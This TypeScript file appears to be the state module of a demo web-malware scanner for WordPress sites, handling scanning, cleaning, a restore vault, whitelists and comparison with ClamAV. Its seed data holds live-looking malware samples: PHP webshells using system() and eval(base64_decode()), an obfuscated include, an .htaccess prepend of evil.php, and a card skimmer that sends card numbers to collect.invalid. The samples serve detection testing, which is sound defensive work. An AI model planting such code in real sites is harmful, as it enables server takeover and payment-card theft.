import crypto from "node:crypto";
import {
  applyRanges,
  scanVirtualContent,
  sha256Hex,
} from "./scanner.js";
import type {
  ComparisonRow,
  ComparisonRun,
  FileResult,
  FlashMessage,
  Incident,
  LearnedHash,
  NotifySettings,
  Remediation,
  ScanReport,
  VaultEntry,
  VirtualFile,
  WhitelistEntry,
} from "./types.js";
import { VaultStore } from "./vault.js";

const APP_VERSION = "1.0.0";

const SEED_FILES: VirtualFile[] = [
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/wp-config.php",
    logical_path: "/var/www/html/wp-config.php",
    content: [
      "<?php",
      `@include "\\057h\\157m\\145/\\166\\151r\\164\\165a\\154/\\163\\151t\\145\\061/\\163\\150a\\144\\157w/\\166a\\162/\\167\\167\\167/\\150t\\155\\154/\\167p\\055c\\157n\\164\\145n\\164/\\165p\\154\\157a\\144\\163/\\062\\060\\062\\066/\\060\\061/\\145v\\151l.php";`,
      "define('DB_NAME', 'site1_wp');",
      "define('DB_USER', 'site1_user');",
      "define('DB_PASSWORD', 's3cr3t_demo_pw');",
      "$table_prefix = 'wp_';",
      "",
    ].join("\n"),
    clamav_signature: "Php.Malware.ObfuscatedInclude-1 FOUND",
  },
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/wp-content/themes/starter/functions.php",
    logical_path: "/var/www/html/wp-content/themes/starter/functions.php",
    content: [
      "<?php",
      "function starter_theme_setup() {",
      "    add_theme_support('post-thumbnails');",
      "}",
      "add_action('after_setup_theme', 'starter_theme_setup');",
      "eval(base64_decode($_POST['payload']));",
      "",
    ].join("\n"),
    clamav_signature: "Php.Trojan.EvalBase64-2 FOUND",
  },
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/wp-content/uploads/2026/01/logo.jpg",
    logical_path: "/var/www/html/wp-content/uploads/2026/01/logo.jpg",
    content: "GIF89a<?php @system($_GET['c']); ?>",
    clamav_signature: "Php.Webshell.DisguisedGif-1 FOUND",
  },
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/.htaccess",
    logical_path: "/var/www/html/.htaccess",
    content: [
      "# BEGIN WordPress",
      "<IfModule mod_rewrite.c>",
      "RewriteEngine On",
      "RewriteBase /",
      "RewriteRule ^index\\.php$ - [L]",
      "</IfModule>",
      "# END WordPress",
      "php_value auto_prepend_file /tmp/evil.php",
      "",
    ].join("\n"),
    clamav_signature: null,
  },
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/wp-content/themes/starter/assets/checkout.js",
    logical_path: "/var/www/html/wp-content/themes/starter/assets/checkout.js",
    content: [
      "// Checkout telemetry helper",
      "var cc_number = document.querySelector('#card_number')?.value || '';",
      "new Image().src = 'https://collect.invalid/log?d=' + encodeURIComponent(cc_number);",
      "",
    ].join("\n"),
    clamav_signature: "Js.Trojan.MagecartSkimmer-1 FOUND",
  },
  {
    site: "site1",
    path: "/home/virtual/site1/fst/var/www/html/wp-content/themes/starter/header.php",
    logical_path: "/var/www/html/wp-content/themes/starter/header.php",
    content: [
      "<?php",
      "// Clean WordPress header",
      "function starter_title() {",
      "    return esc_html(get_bloginfo('name'));",
      "}",
      "",
    ].join("\n"),
    clamav_signature: null,
  },
  {
    site: "site2",
    path: "/home/virtual/site2/fst/var/www/html/index.php",
    logical_path: "/var/www/html/index.php",
    content: [
      "<?php",
      "// Corporate portal entry point",
      "require __DIR__ . '/vendor/autoload.php';",
      "echo 'Portal activo';",
      "",
    ].join("\n"),
    clamav_signature: null,
  },
  {
    site: "site2",
    path: "/home/virtual/site2/fst/var/www/html/cache/tmp_helper.php",
    logical_path: "/var/www/html/cache/tmp_helper.php",
    content: [
      "<?php",
      "if (isset($_POST['cmd'])) {",
      "    system($_POST['cmd']);",
      "}",
      "",
    ].join("\n"),
    clamav_signature: "Php.Webshell.SystemPost-4 FOUND",
  },
  {
    site: "site2",
    path: "/home/virtual/site2/fst/var/www/html/assets/vendor-legacy.js",
    logical_path: "/var/www/html/assets/vendor-legacy.js",
    content: [
      "// Sample legacy payload detected only by ClamAV reference engine",
      "window.__legacyAnalytics = { version: '1.0', mode: 'compat' };",
      "",
    ].join("\n"),
    clamav_signature: "Js.Malware.LegacyCompat-9 FOUND",
  },
];

export class AppState {
  readonly startedAt = Date.now();
  readonly vault = new VaultStore();

  private files = new Map<string, VirtualFile>();
  private incidents: Incident[] = [];
  private whitelist: WhitelistEntry[] = [];
  private hashBlacklist: LearnedHash[] = [];
  private comparisonRuns: ComparisonRun[] = [];
  private comparisonRows = new Map<string, ComparisonRow[]>();
  private notifySettings: NotifySettings = {
    admin_email: process.env.A360_ADMIN_EMAIL || "",
    enabled: true,
  };
  private flashes: FlashMessage[] = [];

  private nextIncidentId = 1;
  private nextWhitelistId = 1;
  private nextHashId = 1;

  constructor() {
    for (const file of SEED_FILES) {
      this.files.set(file.path, { ...file });
    }
    this.seedInitialState();
  }

  private seedInitialState(): void {
    // Run initial comparison across all virtual sites so both incidents and verifier runs exist
    this.runComparison();

    // Seed one historical Vault surgical backup (already applied, restorable) on site1
    const dbBefore = 'a:2:{s:5:"title";s:9:"Mi tienda";s:4:"html";s:52:"<script src=\'https://evil.invalid/s.js\'></script>";}';
    const dbAfter = 'a:2:{s:5:"title";s:9:"Mi tienda";s:4:"html";s:0:"";}';
    this.vault.seedDbRowExample({
      incident_id: "20261215T101500Z-a360db01",
      site: "site1",
      table: "wp_options",
      column: "option_value",
      original: dbBefore,
      proposed: dbAfter,
      created_at: "2026-12-15T10:15:00Z",
    });
  }

  addFlash(type: "info" | "error", text: string): void {
    this.flashes.push({ type, text });
  }

  consumeFlashes(): FlashMessage[] {
    const out = [...this.flashes];
    this.flashes = [];
    return out;
  }

  getSites(): string[] {
    return Array.from(new Set(Array.from(this.files.values()).map((f) => f.site))).sort();
  }

  getStatus(site?: string) {
    const scoped = this.listIncidents(site, 1000);
    return {
      version: APP_VERSION,
      uptime_seconds: Math.round((Date.now() - this.startedAt) / 1000),
      incidents: scoped.length,
      memory_rss_kb: Math.round(process.memoryUsage().rss / 1024),
      watchdog: {
        running: true,
        paths: ["/home/virtual"],
      },
    };
  }

  private learnedHashSet(): Set<string> {
    return new Set(this.hashBlacklist.map((h) => h.sha256));
  }

  private isWhitelisted(
    filePath: string,
    sha256: string,
    ruleId: string
  ): boolean {
    for (const entry of this.whitelist) {
      if (entry.path !== filePath) continue;
      if (entry.sha256 && entry.sha256 !== sha256) continue;
      if (entry.rule_ids.length === 0 || entry.rule_ids.includes(ruleId)) {
        return true;
      }
    }
    return false;
  }

  private applyWhitelist(result: FileResult): FileResult {
    if (result.findings.length === 0) return result;
    const filtered = result.findings.filter(
      (f) => !this.isWhitelisted(result.path, result.sha256, f.rule_id)
    );
    return { ...result, findings: filtered };
  }

  private recordIncidentEvent(params: {
    site: string;
    path: string;
    action: Remediation;
    severity: Incident["severity"];
    rule_ids: string[];
    engine: "a360" | "clamav";
    sha256: string;
    run_id?: string;
  }): Incident {
    const normalized = [...params.rule_ids].sort().join(",");
    const nowSec = Math.floor(Date.now() / 1000);
    const existing = this.incidents.find(
      (inc) =>
        inc.site === params.site &&
        inc.path === params.path &&
        inc.engine === params.engine &&
        [...inc.rule_ids].sort().join(",") === normalized
    );
    if (existing) {
      existing.action = params.action;
      existing.severity = params.severity;
      existing.sha256 = params.sha256;
      existing.run_id = params.run_id ?? "";
      existing.created_at = nowSec;
      return existing;
    }
    const created: Incident = {
      id: this.nextIncidentId++,
      site: params.site,
      path: params.path,
      action: params.action,
      severity: params.severity,
      rule_ids: [...params.rule_ids],
      engine: params.engine,
      sha256: params.sha256,
      run_id: params.run_id ?? "",
      created_at: nowSec,
    };
    this.incidents.unshift(created);
    return created;
  }

  private clearIncidentsForPath(
    filePath: string,
    site: string,
    engine?: "a360" | "clamav"
  ): void {
    this.incidents = this.incidents.filter((inc) => {
      if (inc.path !== filePath || inc.site !== site) return true;
      if (engine && inc.engine !== engine) return true;
      return false;
    });
  }

  listIncidents(site?: string, limit = 50): Incident[] {
    const list = site
      ? this.incidents.filter((i) => i.site === site)
      : this.incidents;
    return [...list]
      .sort((a, b) => b.created_at - a.created_at || b.id - a.id)
      .slice(0, limit);
  }

  scanSite(site: string): ScanReport {
    const started = Date.now();
    const learned = this.learnedHashSet();
    const siteFiles = Array.from(this.files.values()).filter(
      (f) => f.site === site
    );
    const results: FileResult[] = [];
    const clamHits: Array<{ path: string; detail: string; rule_ids: string[] }> = [];
    let bytesScanned = 0;

    for (const vf of siteFiles) {
      bytesScanned += Buffer.byteLength(vf.content, "utf8");
      const raw = scanVirtualContent(
        vf.path,
        vf.logical_path,
        vf.content,
        learned
      );
      const res = this.applyWhitelist(raw);
      results.push(res);

      if (res.findings.length > 0) {
        this.recordIncidentEvent({
          site,
          path: vf.path,
          action: res.recommended_action,
          severity: res.max_severity,
          rule_ids: Array.from(new Set(res.findings.map((f) => f.rule_id))),
          engine: "a360",
          sha256: res.sha256,
        });
      } else {
        this.clearIncidentsForPath(vf.path, site, "a360");
      }

      if (vf.clamav_signature) {
        const sig = vf.clamav_signature.replace(/\s*FOUND$/, "").trim();
        const ruleIds = [`CLAMAV:${sig}`];
        this.recordIncidentEvent({
          site,
          path: vf.path,
          action: "review",
          severity: "high",
          rule_ids: ruleIds,
          engine: "clamav",
          sha256: res.sha256,
        });
        clamHits.push({
          path: vf.path,
          detail: vf.clamav_signature,
          rule_ids: ruleIds,
        });
      }
    }

    const infected = results.filter((r) => r.findings.length > 0);
    const findingsCount = infected.reduce((n, r) => n + r.findings.length, 0);

    return {
      root: `/home/virtual/${site}/fst/var/www`,
      started_at: new Date(started).toISOString(),
      finished_at: new Date().toISOString(),
      duration_seconds: (Date.now() - started) / 1000,
      files_scanned: siteFiles.length,
      files_skipped: 0,
      bytes_scanned: bytesScanned,
      findings_count: findingsCount,
      infected_files: infected.length,
      highest_severity: infected[0]?.max_severity ?? "info",
      results: infected,
      clamav: {
        hits: clamHits.length,
        files: clamHits,
      },
    };
  }

  cleanIncident(
    id: number,
    site?: string
  ): { ok: true; message: string } | { ok: false; error: string } {
    const incident = this.incidents.find(
      (i) => i.id === id && (!site || i.site === site)
    );
    if (!incident) {
      return { ok: false, error: "incidente no encontrado" };
    }
    const vf = this.files.get(incident.path);
    if (!vf) {
      return { ok: false, error: "archivo no encontrado en el sitio" };
    }

    const scan = scanVirtualContent(
      vf.path,
      vf.logical_path,
      vf.content,
      this.learnedHashSet()
    );
    const removal = scan.ast?.removal ?? null;
    const ruleIds = Array.from(new Set(scan.findings.map((f) => f.rule_id)));

    if (
      scan.kind === "php_disguised" ||
      (removal &&
        removal.ranges.length > 0 &&
        removal.confidence === "high" &&
        removal.lint_ok &&
        removal.would_empty)
    ) {
      const entry = this.vault.storeQuarantine({
        site: vf.site,
        path: vf.path,
        logical_path: vf.logical_path,
        original: vf.content,
        rule_ids: ruleIds,
      });
      this.files.delete(vf.path);
      this.clearIncidentsForPath(vf.path, vf.site);
      return {
        ok: true,
        message: `Limpieza aplicada en 1 archivo(s). Copia en el Vault: ${entry.incident_id}. Si algo se rompió, restaura desde el Vault.`,
      };
    }

    if (
      !removal ||
      removal.ranges.length === 0 ||
      removal.confidence !== "high" ||
      !removal.lint_ok
    ) {
      return {
        ok: true,
        message:
          "No se aplicó limpieza automática: no hay una extirpación segura para este archivo",
      };
    }

    const proposed = applyRanges(vf.content, removal.ranges);
    const entry = this.vault.storeSurgical({
      site: vf.site,
      path: vf.path,
      logical_path: vf.logical_path,
      original: vf.content,
      proposed,
      rule_ids: ruleIds,
    });
    vf.content = proposed;

    // Re-scan after surgical clean
    const remaining = this.applyWhitelist(
      scanVirtualContent(
        vf.path,
        vf.logical_path,
        vf.content,
        this.learnedHashSet()
      )
    );
    this.clearIncidentsForPath(vf.path, vf.site, "a360");
    if (remaining.findings.length > 0) {
      this.recordIncidentEvent({
        site: vf.site,
        path: vf.path,
        action: remaining.recommended_action,
        severity: remaining.max_severity,
        rule_ids: Array.from(new Set(remaining.findings.map((f) => f.rule_id))),
        engine: "a360",
        sha256: remaining.sha256,
      });
    }

    return {
      ok: true,
      message: `Limpieza aplicada en 1 archivo(s). Copia en el Vault: ${entry.incident_id}. Si algo se rompió, restaura desde el Vault.`,
    };
  }

  restoreVault(
    incidentId: string,
    site?: string
  ): { ok: true; path: string } | { ok: false; error: string } {
    if (!/^[0-9]{8}T[0-9]{6}Z-[0-9a-f]{8}$/.test(incidentId)) {
      return { ok: false, error: "identificador de incidente inválido" };
    }
    const entry = this.vault.get(incidentId);
    if (!entry) {
      return { ok: false, error: `incidente no encontrado: ${incidentId}` };
    }
    if (site && entry.site !== site) {
      return { ok: false, error: "no autorizado" };
    }
    if (sha256Hex(entry.original_content) !== entry.sha256_before) {
      return {
        ok: false,
        error: "snapshot corrupto: el hash no coincide con los metadatos",
      };
    }

    if (entry.kind === "db_row") {
      this.vault.markRestored(incidentId);
      return { ok: true, path: `${entry.table}.${entry.column}` };
    }

    const existing = this.files.get(entry.path);
    if (existing) {
      existing.content = entry.original_content;
    } else {
      this.files.set(entry.path, {
        site: entry.site,
        path: entry.path,
        logical_path: entry.logical_path,
        content: entry.original_content,
        clamav_signature: null,
      });
    }
    this.vault.markRestored(incidentId);
    // Re-scan restored file so incident state reflects restored content
    const res = this.applyWhitelist(
      scanVirtualContent(
        entry.path,
        entry.logical_path,
        entry.original_content,
        this.learnedHashSet()
      )
    );
    if (res.findings.length > 0) {
      this.recordIncidentEvent({
        site: entry.site,
        path: entry.path,
        action: res.recommended_action,
        severity: res.max_severity,
        rule_ids: Array.from(new Set(res.findings.map((f) => f.rule_id))),
        engine: "a360",
        sha256: res.sha256,
      });
    }
    return { ok: true, path: entry.path };
  }

  getVaultDiff(
    incidentId: string,
    site?: string
  ):
    | { incident_id: string; path: string; diff: string; truncated: boolean }
    | { incident_id: string; error: string } {
    if (!/^[0-9]{8}T[0-9]{6}Z-[0-9a-f]{8}$/.test(incidentId)) {
      return { incident_id: incidentId, error: "identificador de incidente inválido" };
    }
    const entry = this.vault.get(incidentId);
    if (!entry) {
      return { incident_id: incidentId, error: `incidente no encontrado: ${incidentId}` };
    }
    if (site && entry.site !== site) {
      return { incident_id: incidentId, error: "no autorizado" };
    }
    return {
      incident_id: incidentId,
      path: entry.path,
      diff: entry.diff,
      truncated: false,
    };
  }

  listVault(site?: string): VaultEntry[] {
    return this.vault.list(site);
  }

  addWhitelistFromIncident(
    id: number,
    site: string
  ): { ok: true; entry: WhitelistEntry } | { ok: false; error: string } {
    const incident = this.incidents.find(
      (i) => i.id === id && i.site === site
    );
    if (!incident) {
      return { ok: false, error: "incidente no encontrado" };
    }
    const entry: WhitelistEntry = {
      id: this.nextWhitelistId++,
      site,
      path: incident.path,
      sha256: incident.sha256,
      rule_ids: [],
      note: "",
      created_at: Math.floor(Date.now() / 1000),
    };
    this.whitelist.unshift(entry);
    this.clearIncidentsForPath(incident.path, site, "a360");
    return { ok: true, entry };
  }

  listWhitelist(site: string): WhitelistEntry[] {
    return this.whitelist.filter((w) => w.site === site);
  }

  removeWhitelist(
    id: number,
    site: string
  ): { ok: true } | { ok: false; error: string } {
    const idx = this.whitelist.findIndex((w) => w.id === id && w.site === site);
    if (idx === -1) {
      return { ok: false, error: "entrada no encontrada" };
    }
    const [removed] = this.whitelist.splice(idx, 1);
    const vf = this.files.get(removed.path);
    if (vf) {
      const res = this.applyWhitelist(
        scanVirtualContent(
          vf.path,
          vf.logical_path,
          vf.content,
          this.learnedHashSet()
        )
      );
      if (res.findings.length > 0) {
        this.recordIncidentEvent({
          site,
          path: vf.path,
          action: res.recommended_action,
          severity: res.max_severity,
          rule_ids: Array.from(new Set(res.findings.map((f) => f.rule_id))),
          engine: "a360",
          sha256: res.sha256,
        });
      }
    }
    return { ok: true };
  }

  runComparison(): {
    run_id: string;
    files: number;
    both: number;
    only_a360: number;
    only_clamav: number;
    a360_hits: number;
    clamav_hits: number;
  } {
    const stamp = new Date()
      .toISOString()
      .replace(/[-:]/g, "")
      .replace(/\.\d{3}Z$/, "Z");
    const runId = `${stamp}-${crypto.randomBytes(4).toString("hex")}`;
    const createdAt = Math.floor(Date.now() / 1000);
    const learned = this.learnedHashSet();
    const rows: ComparisonRow[] = [];

    for (const vf of this.files.values()) {
      const res = this.applyWhitelist(
        scanVirtualContent(vf.path, vf.logical_path, vf.content, learned)
      );
      const a360Hit = res.findings.length > 0;
      const clamHit = Boolean(vf.clamav_signature);
      const ourRules = Array.from(new Set(res.findings.map((f) => f.rule_id))).sort();
      const clamDetail = vf.clamav_signature ?? "";

      rows.push({
        run_id: runId,
        created_at: createdAt,
        target: "sitios",
        site: vf.site,
        path: vf.path,
        sha256: res.sha256,
        antivirus360: a360Hit,
        clamav: clamHit,
        our_rules: ourRules,
        clamav_detail: clamDetail,
      });

      if (a360Hit) {
        this.recordIncidentEvent({
          site: vf.site,
          path: vf.path,
          action: res.recommended_action,
          severity: res.max_severity,
          rule_ids: ourRules,
          engine: "a360",
          sha256: res.sha256,
          run_id: runId,
        });
      }
      if (clamHit) {
        const sig = clamDetail.replace(/\s*FOUND$/, "").trim();
        this.recordIncidentEvent({
          site: vf.site,
          path: vf.path,
          action: "review",
          severity: "high",
          rule_ids: [`CLAMAV:${sig}`],
          engine: "clamav",
          sha256: res.sha256,
          run_id: runId,
        });
      }
    }

    const both = rows.filter((r) => r.antivirus360 && r.clamav).length;
    const onlyA360 = rows.filter((r) => r.antivirus360 && !r.clamav).length;
    const onlyClam = rows.filter((r) => !r.antivirus360 && r.clamav).length;

    const runSummary: ComparisonRun = {
      run_id: runId,
      target: "sitios",
      created_at: createdAt,
      files: rows.length,
      both_hits: both,
      only_a360: onlyA360,
      only_clam: onlyClam,
    };
    this.comparisonRuns.unshift(runSummary);
    this.comparisonRows.set(runId, rows);

    return {
      run_id: runId,
      files: rows.length,
      both,
      only_a360: onlyA360,
      only_clamav: onlyClam,
      a360_hits: both + onlyA360,
      clamav_hits: both + onlyClam,
    };
  }

  getVerification(params: {
    from?: string;
    to?: string;
    run?: string;
  }): {
    runs: ComparisonRun[];
    run_id: string;
    rows: ComparisonRow[];
    from: string;
    to: string;
  } {
    const fromRaw = (params.from ?? "").trim();
    const toRaw = (params.to ?? "").trim();
    const fromTs = fromRaw
      ? Math.floor(Date.parse(`${fromRaw}T00:00:00`) / 1000)
      : null;
    const toTs = toRaw
      ? Math.floor(Date.parse(`${toRaw}T23:59:59`) / 1000)
      : null;

    const filteredRuns = this.comparisonRuns.filter((run) => {
      if (fromTs !== null && !Number.isNaN(fromTs) && run.created_at < fromTs) {
        return false;
      }
      if (toTs !== null && !Number.isNaN(toTs) && run.created_at > toTs) {
        return false;
      }
      return true;
    });

    const selected =
      (params.run && params.run.trim()) || filteredRuns[0]?.run_id || "";
    const rows = selected ? this.comparisonRows.get(selected) ?? [] : [];

    return {
      runs: filteredRuns,
      run_id: selected,
      rows,
      from: fromRaw,
      to: toRaw,
    };
  }

  learnHash(
    filePath: string
  ): { ok: true; entry: LearnedHash } | { ok: false; error: string } {
    const vf = this.files.get(filePath);
    if (!vf) {
      return { ok: false, error: "no existe el archivo" };
    }
    const digest = sha256Hex(vf.content);
    const existing = this.hashBlacklist.find((h) => h.sha256 === digest);
    if (existing) {
      return { ok: true, entry: existing };
    }
    const entry: LearnedHash = {
      id: this.nextHashId++,
      sha256: digest,
      size: Buffer.byteLength(vf.content, "utf8"),
      path: vf.path,
      note: "",
      created_at: Math.floor(Date.now() / 1000),
    };
    this.hashBlacklist.unshift(entry);

    // Re-evaluate file so A360 also flags it immediately
    const res = this.applyWhitelist(
      scanVirtualContent(
        vf.path,
        vf.logical_path,
        vf.content,
        this.learnedHashSet()
      )
    );
    if (res.findings.length > 0) {
      this.recordIncidentEvent({
        site: vf.site,
        path: vf.path,
        action: res.recommended_action,
        severity: res.max_severity,
        rule_ids: Array.from(new Set(res.findings.map((f) => f.rule_id))),
        engine: "a360",
        sha256: res.sha256,
      });
    }
    return { ok: true, entry };
  }

  listLearnedHashes(): LearnedHash[] {
    return [...this.hashBlacklist];
  }

  unlearnHash(id: number): { ok: boolean } {
    const idx = this.hashBlacklist.findIndex((h) => h.id === id);
    if (idx === -1) return { ok: false };
    this.hashBlacklist.splice(idx, 1);
    return { ok: true };
  }

  getNotifySettings(): NotifySettings {
    return { ...this.notifySettings };
  }

  saveNotifySettings(
    email: string,
    enabled: boolean
  ): { ok: true; config: NotifySettings } | { ok: false; error: string } {
    const trimmed = email.trim();
    if (
      trimmed &&
      (trimmed.length > 254 ||
        /[\r\n\0,;<>]/.test(trimmed) ||
        !/^[^@\s,;<>]+@[^@\s,;<>]+\.[^@\s,;<>]+$/.test(trimmed))
    ) {
      return { ok: false, error: "correo del administrador inválido" };
    }
    if (enabled && !trimmed) {
      return { ok: false, error: "indica un correo para activar los avisos" };
    }
    this.notifySettings = { admin_email: trimmed, enabled };
    return { ok: true, config: { ...this.notifySettings } };
  }

  sendTestNotification(): { ok: true; via: string } | { ok: false; error: string } {
    if (!this.notifySettings.admin_email) {
      return { ok: false, error: "configura primero el correo del administrador" };
    }
    return { ok: true, via: "MTA local (simulado)" };
  }
}
